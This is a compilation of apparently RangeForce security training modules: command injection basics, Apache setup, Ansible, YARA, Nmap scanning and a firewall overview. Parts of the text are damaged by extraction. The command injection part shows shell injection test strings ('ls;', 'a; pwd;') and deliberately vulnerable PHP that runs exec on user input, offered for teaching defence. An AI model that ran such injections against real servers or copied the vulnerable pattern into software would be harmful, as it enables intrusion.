Finding a vulnerability
First you need to think of all the ways your server and the outside world can communicate with each other. Pen testers would probably start with mapping out all available IPs and ports to and out what services are running on a server. We however are going to concentrate on the simplest approach - we’re going to try to attack a server through a website, because a submitted form sends information to the server and probability is high that the server will respond through the website with something in return.
To find a vulnerable form all you need to do is try a bash command in all of the inputs (just like XSS). For example ls; should list all less in whatever directory the webapp is at (Windows servers have different commands, like dir &). Depending on what command is executed in the server you may need to adjust the testing command to ; ls;. Sometimes even when the input is vulnerable you wont know it, because even though the command executes the server doesn’t reveal the results. In this case you could try pinging your server (; ping -c 4 172.521.43.11;) and checking your logs to see if the ping reaches your server.
Example vulnerability
The most obvious form that may be vulnerable is one that clearly executes some system command on the server. Take for example this pinging service. Enter an IP and it’ll ping 4 times and give you the results.
 
Command Injection Basics – RangeForce
  The format of the returned (red) text sure looks like something from a Linux terminal. If you’re familiar with Unix Bash you’ll recognize this as the ping command which works just by supplying the IP: ping 104.244.42.1. In fact, that’s exactly what the server does in this case.
Not all vulnerabilities are so obvious though. Usually the input doesn’t look strange at all.
Here you can upload a le or add an url directing to a le to update your prole image. What you don’t see is that in the background a command called convert is used to crop your image from a rectangle to a circle. To end this kind of a vulnerability you can insert a command separated by semicolons;

Command Injection Basics
You can see that the pwd printed out the web applications current directory in the errors eld. Why does this work? Because there’s a PHP line in the server that looks like this: . And when we insert   as the url then what gets executed in bash is
which stops the convert le and runs our own.
Real world importance
Being able to run commands as a certain user on a system means having almost full access to that account. So everything from your code to database credentials may be available for the hacker. Or if the cyber criminal so chooses he or she can silently replace content on your site that suits his or her preferences.
There are large scale attacks going around that exploit specific vulnerabilities. For example in 2016 an exploit was found on a router that used the NTP servers ability to run commands remotely to build a botnet. Millions of routers were vulnerable to this and there are many more attacks like this against routers and other things connected to the internet.
What I’m saying is Command Injection is still very much a thing and your web application could be scanned for vulnerabilities at any time so make sure to protect yourself.
OMG save my server!
There are many ways to protect against this.
Don’t run system commands
Well obviously this is the perfect protection, but not exactly plausible in every situation. Just make sure you really need to execute system commands before implementing them. A good practice instead is to use methods specically designed for use-cases like this - pcntl_fork and pcntl_exec. Many developers do not like to use these as implementation is not always straight forward. Additionally instead of wget developers should use PHP Client URL library for fetching les from external resources.
Validate user input
If there is no way around executing system commands then you need to make sure the user has not written any malicious code into a form eld. The easiest way is to just check for suspicious symbols like ; and #. This is called blacklisting. To be really sure however you’ll need to instead make sure what kind of strings are allowed and whitelist the symbols. For example if your command accepts a lename then you need to whitelist letters, numbers and the dot ..
Here’s a PHP example with Regex where a user can delete a le:
  if (preg_match('/^[a-zA-Z0-9]+\.[a-z]{1,5}$/g', $filename)) {
          exec('rm {$filename}'); // is filename so execute command
  } else {
          throw new Exception('Not a filename');
}
 exec("convert {$_GET['filename']} -crop 200x200 {$newname}");
 a; pwd; -crop 200x200 {$newname}
https://materials.rangeforce.com/tutorial/2017/02/23/Command-Injection/
3/5
a; pwd;
convert
  
16/05/2021 Command Injection Basics – RangeForce
Whitelisting lenames and URLs might turn out neigh to impossible with a simple regular expression. File names and URLs can contain valid characters which the reg- ex will match against and block.
The next example is vulnerable, as it does no sanitation of user input. The user can insert any malicious code that he can come up with and PHP will execute it on the server.
  if (!empty($_POST['uri'])){
          $newfile = 'uploads/users/'.end(explode('/', $_POST['uri']))
          exec("wget -O {$newfile} {$_POST['uri']}", $o, $r);
          $errors = array_merge($errors, $o);
}
A quick x for this can be the usage of escapeshellarg() method, that will add single quotes around all the user input. This approach is acceptable but not always the best.
As an additional precaution the developer should be aware of is that sometimes he needs to be get additional parameters from the website dynamically. A good example here is ImageMagick, which does image manipulation. The next example is the path shown to the enduser after something unexpected was encountered. Additionally to the lename, the address is indicating acceptance of additonal arguments - x and y, which the user is able to change.
  ../?page=profile_image&id=6&filename=uploads%2Fusers%2F
  image_1_520x347.JPG&x=0&y=0
In this case the code must sanitize also the arguments to allow just integer values to be passed and bail on anything else.
Code review
Regex can get complicated so make sure you have a teammate or coworker review your code and if possible have a tester try their tricks and hacks on it too.
Keep user permissions separate
As a precaution it helps for the administrator of the server to keep the user accounts separate when possible. Most importantly the web application should have no more permissions than absolutely necessary. Especially don’t give it root permissions - that’s just an accident waiting to happen.


### Web Hosting Basics (Apache)

Setting up and managing a web server is one of the many tasks a DevOps engineer should know how to do.

In this module, you will learn how to set up a web server with the use of the Apache HTTP Server.

Setting up a website might be easier than you think. Using Apache is one of the simplest ways to go about it. For those not familiar with it, Apache is a web server software package available on Linux systems. It is one of the most popular web servers on the market, and for good reason. It’s free and completely open-source. But it’s also feature-rich, simple to set up, and easy to work with. Let’s delve into how to set up your website using Apache.

Installing Apache
First of all, if you don’t already have Apache on your machine, you’ll obviously need to install it. To install apache2 on a Linux machine, run these two commands:

sudo apt update
sudo apt install apache2
Running these commands will automatically install all the required packages for you. If you made it through the installation process without encountering any errors, your server should be ready. To test its readiness, use your browser to go to this site: http://LOCALHOST or http://YOUR_IP_ADDRESS. 

Important Files And Directories
Now that you have Apache installed, let’s review some of the more important files and directories of an Apache server!

Content directory
Apache comes with a basic site, the “It works!” page above. It is located at /var/www/html. This directory contains actual web content that you can serve to your users. If you are only hosting one domain on your server, you can add content straight into this directory.

Server configuration directory
All the files that configure Apache are located in /etc/apache2. The main configuration file is /etc/apache2/apache2.conf. It contains some global configurations for your server and is responsible for loading other configuration files. A file named /etc/apache2/ports.conf specifies the ports that Apache will listen on. By default, Apache listens on port 80, and also on port 443 if SSL is enabled. A subdirectory callled /etc/apache2/sites-available/ stores the site-specific configuration files for each virtual host. That’s different than the /etc/apache2/sites-enabled/ subdirectory, which stores sites that have been enabled. When a site is enabled, Apache will read the files in this directory to complete that site’s configuration.

Server logs directory
Apache stores its access logs in /var/log/apache2/access.log and its error logs in /var/log/apache2/error.log.

Some Basic Commands
The following are some basic commands that you will need in order to manage your server. You can enable your Apache site by using the command a2ensite (Apache 2 enable site) and disable it by using a2dissite (Apache 2 disable site).

sudo a2ensite YOUR_DOMAIN.conf
sudo a2dissite YOUR_DOMAIN.conf
YOUR_DOMAIN is the name of your site’s virtual host configuration file, minus the “.conf” extension. We’ll see an example of this below. To start or stop your Apache server, you can run:

sudo systemctl start apache2
sudo systemctl stop apache2
You can also restart your server with one command using. To do so, use:

sudo systemctl restart apache2
Sometimes, when making configuration changes, you don’t want to spend the time and effort it takes to restart your server. In these situations, instead of restarting the server, you can try reloading it by using the following command.

sudo systemctl reload apache2
Setting Up Virtual Hosts
What if you need to host multiple websites on the same server? Virtual hosts enable you do that. It’s a method for allowing multiple domain names to use the same physical server and share computational resources. If you’ll be hosting multiple sites on the same server, it’s a good idea to not store all your web content in the same location (/var/www/html). Instead, you should create a separate directory for each of your domains. Let’s say that we are creating a site with the domain name “mysite.com”.

sudo mkdir /var/www/mysite.com
You can then fill web content for that domain in the domain-specific directory. The following command creates an empty index file for your site.

sudo touch /var/www/mysite.com/index.html
The contents of that index file could be as simple as the following:
```html
<html>
   <body>
       <h1>This is your index page :) </h1>
   </body>
</html>
```
For Apache to serve your content, it will need configuration files for this specific domain. So you need to create a configuration file named “YOUR_DOMAIN.conf” in the “sites-available” directory. You can do so using the following command:

sudo touch /etc/apache2/sites-available/mysite.com.conf
Apache comes with a default configuration file located at /etc/apache2/sites-available/000-default.conf. You can copy the contents over and make modifications as necessary.

<VirtualHost *:80>
   ServerAdmin admin@mysite.com
   ServerName mysite.com
   DocumentRoot /var/www/mysite.com
   ErrorLog ${APACHE_LOG_DIR}/error.log
   CustomLog ${APACHE_LOG_DIR}/access.log combined
</VirtualHost>
The “DocumentRoot” line specifies the location of the web content used for this site. The “ServerName” line specifies what users should type in the address bar to reach your site. Finally, you should put your email address in the “ServerAdmin” line so that your users will have someone to contact when they experience issues with the site. Now you are all done configuring your site! Simple, right? When your site is ready, you can enable it by running:

sudo a2ensite mysite.com.conf
It’s also a good idea to disable the default site that came with Apache. Use this command to do that:

sudo a2dissite 000-default.conf
Finally, check for configuration errors and reload Apache to finalize your changes.

sudo apache2ctl configtest
sudo systemctl reload apache2
Hurray! Now when you browse to http://YOUR_DOMAIN, you should see an HTML page that says:

Index Page

Your site is now running and ready to serve the Internet!

Conclusion
Apache is an easy-to-use web server that is widely adopted in the industry. As evidence of that, in just a few minutes today, you learned how to set up your website using Apache. You’re off to a great start, and where you go from here on the web is up to you!

### Ansible Introduction

Ansible is an open-source software that is used for application deployment, configuration management and infrastructure orchestration.

In this module, you will configure your first inventory file and install software on a remote server using an Ansible playbook.

This module is an introduction to using Ansible. You are provided with an example Ansible playbook and tasked with installing the LAMP stack on an Ubuntu server.

Ansible is simple open source automation engine which simplifies provisioning, configuration management and deployment of applications. It is available for all popular platforms and is meant to be easy to install and configure.

Ansible playbooks describe automation jobs. They are written using YAML, which is a human-readable data-serialization language. Playbooks contain tasks which are to be executed on hosts. By default, Ansible connects to the target host over SSH.

For more information about Ansible core concepts, you should refer to the official documentation.

LAMP stack is a web service stack which consists of the Linux operating system, the Apache HTTP Server, the MySQL relational database management system, and the PHP programming language.

https://docs.ansible.com/ansible/latest/network/getting_started/basic_concepts.html

Configure Hosts File
In order to actually use Ansible to manage another server, you will need to configure the host information.

The default location for inventory is a file called /etc/ansible/hosts. The server's IP address you will be configuring with Ansible is 192.168.6.2. You can freely add this to the end of the file as the actual location in the file is not important. The file itself usually contains just a list of IP and/or domain addresses.


### YARA Introduction

Malware detection is often done through the identification of certain features of known malicious files. YARA is a tool that identifies malware by creating descriptions that look for certain characteristics.

In this module, you will learn how install YARA and use a rule to identify a malicious file.

LEARNING OUTCOMES

Knows how to install Yara.
Learner uses a Yara rule to identify a malicious file.

One day you receive a suspicious email from a "John Smith" with attached files in it. You hesitate to open those files. Fortunately, a friend of yours, who does security research, has volunteered to help you out a bit. He states that obviously, these attachments are not meant for opening and execution. He also sends you a file with a *.yar file extension and says you can use this to check if the files are malicious. Unfortunately, that is all he had time for as he had some urgent business to attend to.

With some quick research you find out that this file can be used with a tool called Yara. You can read and edit the content of the rule file, but without Yara, it is no use, so you decide to install it and test it out.

Have you ever wondered how malware is detected? How do malware scanners work? How does Gmail know that the suspicious attachment you got was “dangerous”?

After all, malware comes in all shapes and sizes, and there is no one characteristic that tells you whether a file can cause harm or not.

How is Malware Detected?
Malware detection is often done through the identification of certain features of known malicious files.

One way of detecting malware is to calculate a hash of the suspected file and compare it to the hashes of known malware.

Sometimes, antivirus software scans for a particular string in a file that identifies particular strains or entire families of malware. Antivirus software might also search for a sequence of bytes that are typical of a specific virus or trojan.

The tool that we are going to talk about today, YARA, takes this latter approach. Let’s dive into how YARA detects malware files, how you can install and use YARA, and how to author your own YARA rules for customized malware detection!

What is YARA?
YARA is a tool that identifies malware by creating descriptions that look for certain characteristics. Each description can be either a text or a binary pattern. These descriptions are called “rules”. And by using rules that specify regex patterns, YARA enables the detection of specific patterns in files that might indicate that the file is malicious.

By using hex patterns, plain text patterns, wild-cards, case-insensitive strings, and special operators, YARA rules can be incredibly diverse and effective at detecting a wide range of malware signatures.

Let’s take a look at the below example. (Example is taken from YARA’s official documentation here:https://yara.readthedocs.io/en/latest/)

rule silent_banker : banker
{
   meta:
       description = "This is just an example"
       threat_level = 3
       in_the_wild = true
   strings:
       $a = {6A 40 68 00 30 00 00 6A 14 8D 91}
       $b = {8D 4D B0 2B C1 83 C0 27 99 6A 4E 59 F7 F9}
       $c = "UVODFRYSIHLNWPEJXQZAKCBGMT"
   condition:
       $a or $b or $c
}
This above rule tells YARA that any file that contains one of the following strings:

6A 40 68 00 30 00 00 6A 14 8D 91
8D 4D B0 2B C1 83 C0 27 99 6A 4E 59 F7 F9
"UVODFRYSIHLNWPEJXQZAKCBGMT"
Should be flagged as the Silent Banker Trojan. Note that the first two strings are hex patterns and the third one is a text pattern.

(The Silent Banker Trojan is a Trojan virus that steals banking credentials from your computer. Read more about it [here](https://web.archive.org/web/20201124095911/https://cynmackley.com/2008/02/15/beware-of-the-silent-banker/).)

Installing YARA
YARA is multiplatform and supports both Windows and Unix based systems. You can use it both as a command-line tool as well as a Python extension to use in your Python scripts.

For a complete guide for installing YARA on different platforms and installing the Python extension, please refer to the official documentation [here](https://yara.readthedocs.io/en/latest/gettingstarted.html#compiling-and-installing-yara). Let’s go through how to install YARA from the source tarball in this article.

First, download the dependencies that YARA needs. You’ll need automake, autoconf, libtool, make, gcc, and pkg-config.

sudo apt-get install automake libtool make gcc pkg-config autoconf libssl-dev libmagic-dev

Next, download the tarball for the latest version of YARA, and get it prepared for compilation:

tar -zxf v<version>.tar.gz

cd yara-<version>

./bootstrap.sh

Next, compile and install YARA:

./configure --with-crypto --enable-magic

make

sudo make install

Update shared libraries:

sudo ldconfig

At last, check that everything is installed correctly by running the test cases:

make check

Getting a Set of Rules to use
While you could write your own rules, there are plenty of well-defined YARA rules files available for download on Github.

For example, you can find a list of already-written YARA rules in the awesome-yara repository:

InQuest/awesome-yara - https://github.com/InQuest/awesome-yara

Besides analyzing malware, YARA can also be used to analyze the nature of files and classify file contents. The yara-forensics repository contains rules for determining file types by detecting magic bytes.

Xumeiquer/yara-forensics - https://github.com/Xumeiquer/yara-forensics

You can simply go to these repositories, find the rules that scan for the signatures that you are looking for and use that file as your YARA command input. You can download a rules file host on Github by using the command:

curl -o FILENAME LINK_TO_FILE

Where FILENAME is the local file name that the downloaded file is going to be saved as, and the LINK_TO_FILE is the address of the file online.

Downloading a specific rule file
For example, let’s say you want to use VirusTotal’s sample.rules- https://github.com/VirusTotal/yara/blob/master/sample.rules

Simply run the command below to download a copy to your computer:

curl -o Desktop/sample.yara https://raw.githubusercontent.com/VirusTotal/yara/master/sample.rules

Now, you have a copy of the rules stored in the sample.yara file on your desktop!

Running YARA
To run YARA from the command line, run the command:

yara [OPTIONS] RULES_FILE TARGET

The RULES_FILE points to a file that stores the YARA rules that you want to use, while TARGET points to a file, a folder or a process to be scanned.

For example, let’s analyze if a random file is a PDF using YARA!

We would first need to download the rules file that identifies a PDF from the yara_forensics repository:

curl -o Desktop/pdf.yara https://raw.githubusercontent.com/Xumeiquer/yara-forensics/master/file/pdf.yar

We can then run the YARA rules against the file we want to analyze:

yara Desktop/pdf.yara TARGET_FILE_TO_ANALYZE

Good Luck!
There are many more ways of detecting malware, but YARA is a powerful way to detect and classify many different kinds of malicious files. Good luck with your journey of using YARA!

https://yara.readthedocs.io/en/latest/
https://www.virustotal.com/gui/
https://www.hybrid-analysis.com/

### Nmap: Basics

Nmap, also known as network mapper, is a free and open-source security tool widely known for its powerful network discovery, enumeration and security auditing abilities.

In this module, you will learn the basics of Nmap, including:

how to find online hosts on your network;
how to detect open ports and listening services;
how to fingerprint hosts based on running services;
how to use Nmap's scripts.

LEARNING OUTCOMES

Knows how to find online hosts on a network.
Knows how to detect open ports and listening services.
Knows how to fingerprint hosts based on running services.
Knows how to use Nmap's scripts.

Nmap, also known as network mapper, is a free and open-source security tool widely known for its powerful network discovery, enumeration and security auditing abilities. Network administrators utilize Nmap to establish a network map and get more information about what’s going on inside the network: which hosts are online, what ports are open, which services are oered, and more.
However, Nmap has evolved to become more than just a port-scanning tool - it’s also used for service monitoring, vulnerability detection and exploitation just to name a few.
Installation
The quickest way to get up and running is by installing Nmap through the APT package manager:
  sudo apt install nmap
Target specication
Before we jump into network scanning, it’s important to dene and understand the methods that can be used to specify which targets to scan. The simplest way is specifying only one host, without any additional parameters:
  nmap scanme.nmap.org
Multiple hosts can be specied in subnet or IP range, either from the command line or a le:
  nmap 192.168.1.0/24 # Scan a whole subnet
  nmap 192.168.2.100-200 # Scan IP range
  nmap 192.168.1.0/24 192.168.2.100-200 # Same as both of the above
  nmap -iL targets.txt # Scan all IP addresses in text file

It’s also possible to exclude IP addresses from the scan:
  nmap --exclude 192.168.6.1.1 192.168.1.0/24 # Can also be subnet or
  nmap --excludefile targets.txt 192.168.1.0/24 # Exclude hosts present

Host discovery
Nmap optimizes port scan speed by rst checking if the target is online before attempting to scan any ports. This is called host discovery or ping scanning and is enabled in every scan by default.
To determine target availability, Nmap sends an ICMP echo request (ping), ICMP timestamp request and probes TCP ports 80 and 443. In local networks, only ARP requests are utilized for host discovery.
Running a host-discovery-only scan is possible in case we only want to see which hosts are online:
  nmap -sn 192.168.1.0/24
It’s often the case that hosts are congured to reject ICMP packets, in which case no ports are scanned as the target is seen as oine. In this case, we can make use of the pingless scan to skip host discovery and jump straight into port scanning:
  nmap -Pn 192.168.6.1
Another great feature of Nmap is operating system detection, which is enabled with the -O ag:
  nmap -O 192.168.6.1
Note that OS detection results are not 100% accurate and may vary depending on what and how many services have been exposed. It’s always best to analyze port scan results and manually determine the OS being used.
Port scanning
Nmap will by default scan only the most common 1,000 TCP ports of any given target, so it’s common to make use of the -p ag to specify which ports to scan:
  nmap -p 80 scanme.nmap.org # Scan only port 80
  nmap -p- scanme.nmap.org # Scan all 65535 ports
  nmap -p 1-100, 445 scanme.nmap.org # Scan ports 1 to 100 and 445
However, keep in mind that this will only scan TCP ports and no network scan is complete without a UDP port scan, which we can enable with the -sU ag:
  nmap -sU scanme.nmap.org

Pro tip: use --open to omit closed ports.
For an even quicker scan we can enable the fast scan mode, which scans only the 100
most common ports:
  nmap -F scanme.nmap.org
Nmap recognizes six port states:
open - an application is listening on this port and actively accepting connections; closed - the port is reachable and responds to Nmap’s packets, but there is no application listening;
ltered - Nmap was unable to reach the target port and as a result, couldn’t determine if the port is open. This occurs when a rewall or another network device is dropping the packets before they reach the target;
unltered - Nmap was able to reach the port but couldn’t determine if it’s open or closed;
open|ltered - Nmap was unable to determine if the port is open or ltered; closed|ltered - Occurs only in IP ID idle scan when Nmap is unable to determine if a port is closed or ltered.
Service and version detection
Well-known and popular services are assigned default port numbers by The Internet Assigned Numbers Authority (IANA), in order to establish standards and avoid interfering port numbers.
Nmap determines which service is running on a port via its nmap-services registry le containing well-known services and their corresponding port numbers, originally based on IANA’s port list but with minor modications:
  Fields in this file are: Service name, portnum/protocol, open-frequ
ftp     21/sctp 0.000000
ftp     21/tcp  0.197667
ftp     21/udp  0.004844
ssh     22/sctp 0.000000
ssh     22/tcp  0.182286
ssh     22/udp  0.003905
telnet  23/tcp  0.221265
telnet  23/udp  0.006211
[output omitted]
 File Transfer [Control] | File Tran
 File Transfer [Control]
 File Transfer [Control]
 Secure Shell Login | The Secure She
 Secure Shell Login
 Secure Shell Login
As a result, port scan results may be misleading as an SSH server may easily be congured to listen on port 80/tcp instead of 22/tcp and showing up as HTTP. For more accurate results the service and version detection scan may be enabled with the -sV ag:
  nmap -sV <target>

Nmap is now instructed to communicate with the service directly and retrieve more information about the running service and its version (also known as banner grabbing):
  PORT   STATE SERVICE VERSION
  22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; p
  80/tcp open  http    nginx 1.14.0 (Ubuntu)
Service and version detection scans take much longer to complete but oer more detailed and accurate information about the service.
TCP SYN Scan
Nmap oers various port scanning techniques, each of which dier in functionality and what they’re used for. Understanding how the default TCP SYN scan technique works goes a long way towards being able to use and understand other techniques.
TCP SYN scan is based on the TCP 3-way handshake used to establish a connection between client and server. The client initiates the handshake by sending a SYN packet to the server, if the server responds with SYN/ACK, the client responds back with ACK - at which point the handshake is complete and the connection is established.

client--SYN--wall-->server
client<--SYN/ACK--wall--server
client--ACK--wall-->server

In TCP SYN scanning, Nmap initiates a 3-way handshake but interrupts the handshake when the server responds with SYN/ACK. This is because Nmap already got a conrmation that the port is reachable when the server replied with SYN/ACK, and there is no need to establish a full connection.
Nmap reports a port as ltered if there is no response from the server after sending a SYN packet, which is most likely due to the rewall dropping the packet.

client==SYN==>wall  server

The server responds with an RST (reset) packet if there is no application listening on the requested port. A reset packet may also be indicative of a rewall congured to reject packets and respond with an RST packet, even though there is an application

client--SYN--wall-->server
client<==RST==wall==server

Nmap Scripting Engine
The Nmap Scripting Engine (NSE) is a powerful Nmap feature that allows users to write, execute and share Nmap scripts written to automate various tasks, such as:
Network discovery
More sophisticated version detection Vulnerability detection
Backdoor detection
Vulnerability exploitation
Without going into details, it’s worth mentioning that NSE supports four types of scripts depending on which phase they run in and that each NSE script belongs to at least one category - which you can read about [here](https://nmap.org/book/nse-usage.html).
Nmap ships with over 500 [NSE scripts](https://github.com/nmap/nmap/tree/master/scripts) in a default installation, ready for use. An interesting one seems to be the ssh-auth-methods script. We can guess what it does from its name, but before running it against a target it’s good practice to use the help command to check what the script does, which category it belongs to and how it behaves:
  root@kali:~# nmap --script-help=ssh-auth-methods
  ssh-auth-methods
  Categories: auth intrusive
  https://nmap.org/nsedoc/scripts/ssh-auth-methods.html
    Returns authentication methods that a SSH server supports.
    This is in the "intrusive" category because it starts an authentica
    username which may be invalid. The abandoned connection will likely
The script will connect to an SSH server and check what authentication methods it accepts. This is a very useful script to ensure that the servers in your network aren’t accepting password authentication when you only want to support key-based authentication. Let’s run that against an SSH server:
  root@kali:~# nmap --script=ssh-auth-methods -p 22 scanme.nmap.org
  PORT   STATE SERVICE
  22/tcp open  ssh
  | ssh-auth-methods:
  |   Supported authentication methods:
  |     publickey
|_ password
Script output shows that the target SSH server accepts both public key and password authentication.
And of course, since it’s Nmap, we can already guess there’s powerful exibility and about a million ways we can specify the scripts, but let’s cover the most important methods:
  # Load all scripts in discovery and safe category
  nmap --script discovery,safe <target>
  # Load all scripts with names starting with ftp-
  nmap --script "ftp-*" <target>
  # Load all scripts not belonging in exploit category
  nmap --script "not exploit" <target>

Scan Reports
It’s good practice to save and export all scan results so that they are accessible later and also parsable by a 3rd party software. Nmap supports three major formats when it comes to exporting results:
  nmap -oN results scanme.nmap.org # Normal format
  nmap -oX results scanme.nmap.org # XML format
  nmap -oG results scanme.nmap.org # Grep-able format
  nmap -oA results scanme.nmap.org # All of the above
Conclusion
Knowing how to operate Nmap is essential as it gives you more insight on what’s going on inside your network and allows you to monitor dierent services or even regularly check for security miscongurations and/or vulnerabilities. Logging scan results is as important as regularly checking your network with Nmap - one doesn’t work without the other!

```terminal
root@kali:~# nmap
Nmap 7.91 ( https://nmap.org )
Usage: nmap [Scan Type(s)] [Options] {target specification}
TARGET SPECIFICATION:
  Can pass hostnames, IP addresses, networks, etc.
  Ex: scanme.nmap.org, microsoft.com/24, 192.168.0.1; 10.0.0-255.1-254
  -iL <inputfilename>: Input from list of hosts/networks
  -iR <num hosts>: Choose random targets
  --exclude <host1[,host2][,host3],...>: Exclude hosts/networks
  --excludefile <exclude_file>: Exclude list from file
HOST DISCOVERY:
  -sL: List Scan - simply list targets to scan
  -sn: Ping Scan - disable port scan
  -Pn: Treat all hosts as online -- skip host discovery
  -PS/PA/PU/PY[portlist]: TCP SYN/ACK, UDP or SCTP discovery to given ports
  -PE/PP/PM: ICMP echo, timestamp, and netmask request discovery probes
  -PO[protocol list]: IP Protocol Ping
  -n/-R: Never do DNS resolution/Always resolve [default: sometimes]
  --dns-servers <serv1[,serv2],...>: Specify custom DNS servers
  --system-dns: Use OS's DNS resolver
  --traceroute: Trace hop path to each host
SCAN TECHNIQUES:
  -sS/sT/sA/sW/sM: TCP SYN/Connect()/ACK/Window/Maimon scans
  -sU: UDP Scan
  -sN/sF/sX: TCP Null, FIN, and Xmas scans
  --scanflags <flags>: Customize TCP scan flags
  -sI <zombie host[:probeport]>: Idle scan
  -sY/sZ: SCTP INIT/COOKIE-ECHO scans
  -sO: IP protocol scan
  -b <FTP relay host>: FTP bounce scan
PORT SPECIFICATION AND SCAN ORDER:
  -p <port ranges>: Only scan specified ports
    Ex: -p22; -p1-65535; -p U:53,111,137,T:21-25,80,139,8080,S:9
  --exclude-ports <port ranges>: Exclude the specified ports from scanning
  -F: Fast mode - Scan fewer ports than the default scan
  -r: Scan ports consecutively - don't randomize
  --top-ports <number>: Scan <number> most common ports
  --port-ratio <ratio>: Scan ports more common than <ratio>
SERVICE/VERSION DETECTION:
  -sV: Probe open ports to determine service/version info
  --version-intensity <level>: Set from 0 (light) to 9 (try all probes)
  --version-light: Limit to most likely probes (intensity 2)
  --version-all: Try every single probe (intensity 9)
  --version-trace: Show detailed version scan activity (for debugging)
SCRIPT SCAN:
  -sC: equivalent to --script=default
  --script=<Lua scripts>: <Lua scripts> is a comma separated list of
           directories, script-files or script-categories
  --script-args=<n1=v1,[n2=v2,...]>: provide arguments to scripts
  --script-args-file=filename: provide NSE script args in a file
  --script-trace: Show all data sent and received
  --script-updatedb: Update the script database.
  --script-help=<Lua scripts>: Show help about scripts.
           <Lua scripts> is a comma-separated list of script-files or
           script-categories.
OS DETECTION:
  -O: Enable OS detection
  --osscan-limit: Limit OS detection to promising targets
  --osscan-guess: Guess OS more aggressively
TIMING AND PERFORMANCE:
  Options which take <time> are in seconds, or append 'ms' (milliseconds),
  's' (seconds), 'm' (minutes), or 'h' (hours) to the value (e.g. 30m).
  -T<0-5>: Set timing template (higher is faster)
  --min-hostgroup/max-hostgroup <size>: Parallel host scan group sizes
  --min-parallelism/max-parallelism <numprobes>: Probe parallelization
  --min-rtt-timeout/max-rtt-timeout/initial-rtt-timeout <time>: Specifies
      probe round trip time.
  --max-retries <tries>: Caps number of port scan probe retransmissions.
  --host-timeout <time>: Give up on target after this long
  --scan-delay/--max-scan-delay <time>: Adjust delay between probes
  --min-rate <number>: Send packets no slower than <number> per second
  --max-rate <number>: Send packets no faster than <number> per second
FIREWALL/IDS EVASION AND SPOOFING:
  -f; --mtu <val>: fragment packets (optionally w/given MTU)
  -D <decoy1,decoy2[,ME],...>: Cloak a scan with decoys
  -S <IP_Address>: Spoof source address
  -e <iface>: Use specified interface
  -g/--source-port <portnum>: Use given port number
  --proxies <url1,[url2],...>: Relay connections through HTTP/SOCKS4 proxies
  --data <hex string>: Append a custom payload to sent packets
  --data-string <string>: Append a custom ASCII string to sent packets
  --data-length <num>: Append random data to sent packets
  --ip-options <options>: Send packets with specified ip options
  --ttl <val>: Set IP time-to-live field
  --spoof-mac <mac address/prefix/vendor name>: Spoof your MAC address
  --badsum: Send packets with a bogus TCP/UDP/SCTP checksum
OUTPUT:
  -oN/-oX/-oS/-oG <file>: Output scan in normal, XML, s|<rIpt kIddi3,
     and Grepable format, respectively, to the given filename.
  -oA <basename>: Output in the three major formats at once
  -v: Increase verbosity level (use -vv or more for greater effect)
  -d: Increase debugging level (use -dd or more for greater effect)
  --reason: Display the reason a port is in a particular state
  --open: Only show open (or possibly open) ports
  --packet-trace: Show all packets sent and received
  --iflist: Print host interfaces and routes (for debugging)
  --append-output: Append to rather than clobber specified output files
  --resume <filename>: Resume an aborted scan
  --stylesheet <path/URL>: XSL stylesheet to transform XML output to HTML
  --webxml: Reference stylesheet from Nmap.Org for more portable XML
  --no-stylesheet: Prevent associating of XSL stylesheet w/XML output
MISC:
  -6: Enable IPv6 scanning
  -A: Enable OS detection, version detection, script scanning, and traceroute
  --datadir <dirname>: Specify custom Nmap data file location
  --send-eth/--send-ip: Send using raw ethernet frames or IP packets
  --privileged: Assume that the user is fully privileged
  --unprivileged: Assume the user lacks raw socket privileges
  -V: Print version number
  -h: Print this help summary page.
EXAMPLES:
  nmap -v -A scanme.nmap.org
  nmap -v -sn 192.168.0.0/16 10.0.0.0/8
  nmap -v -iR 10000 -Pn -p 80
SEE THE MAN PAGE (https://nmap.org/book/man.html) FOR MORE OPTIONS AND EXAMPLES
root@kali:~# ^C
```

### Firewall Overview

Firewall, network or host based, is a crucial element in an IT environment.

In this module you will go over the very basics of what a firewall is, what is its purpose and what sort of firewall are out there.

LEARNING OUTCOMES

A novice IT enthusiast has a general idea of what a firewall is.

Introduction
In the broadest sense, firewall is a mechanism that allows you to govern the traffic that goes through it, thereby allowing you to dictate what kind of traffic is allowed, or denied, between the firewalled infrastructure and the outer network.

To ensure that it's working effectively, a firewall has to be configured properly. A poorly configured firewall will just become another vulnerability.

It is an essential component of IT security, the first line of defense from the network outside the protected perimeter.

**Rules and Policies**
A rule controls what kind of traffic is allowed, or denied.

For example, let's take a look at a rule allowing inbound TCP traffic on port 8080 (Linux & Windows).

On Linux, the most common tool to manage the firewall is iptables, which will be used for the example below.

`iptables -A INPUT -i eth0 -p tcp --dport 8080 -j ACCEPT`
Let's break it down:

`-A INPUT`: Append a new rule to the end of the INPUT chain.
`-i eth0`: The interface from which the traffic would come through.
`-p tcp`: Specified protocol.
`--dport 8080`: Destination port to which the traffic arrives.
`-j ACCEPT`: Action for the configured rule.

On Windows, while you could use Windows Defender Firewall GUI to manage firewall rules, when working with rules in bulk, you would be better off using PowerShell to accomplish that.
The following example will use PowerShell Splatting to create a firewall rule:
```powershell
$params = @{
    Name = "Custom-Web-In-TCP"
    DisplayName = "Custom Web (TCP-In)"
    Description = "Allow Inbound Traffic to Custom Website."
    Enabled = "True"
    Profile = @("Domain", "Private")
    Direction = "Inbound"
    Action = "Allow"
    Protocol = "TCP"
    LocalPort = 8080
}
New-NetFirewallRule @params
```
Let's break it down:
`Name`, `DisplayName`, `Description`: Parameters taking in descriptive information, where Name and DisplayName are trying to adhere to the default Windows Firewall naming scheme.
`Enabled`: Status of the rule, showing whether the rule will be enabled. (You can create rules and decide to enable them later at some point.)
`Profile`: Windows Firewall Profiles that will be affected by the rule.
`Direction`: Direction of the traffic for the rule.
`Action`: Parameter that dictates whether the traffic will be allowed or denied based on this rule.
`Protocol`: Specified protocol.
`LocalPort`: Local port you direct the rule to.

A ruleset is a collection of rules describing the traffic flow and a policy states how the rulesets should behave, in terms of how loose or strict the traffic constraints should be and what kind of traffic should be allowed.

**Firewall States**
Stateless and stateful firewall types describe what aspects of the transport layer they use to filter traffic.

Stateless firewalls filter packets one by one and look only for source and destination information. They lack full visibility into the traffic that goes through.

Stateful firewalls filter sessions of packets. The connection initiating packets determine whether the rest of the packets are allowed through without further inspection. Both firewall types have their pros and cons.

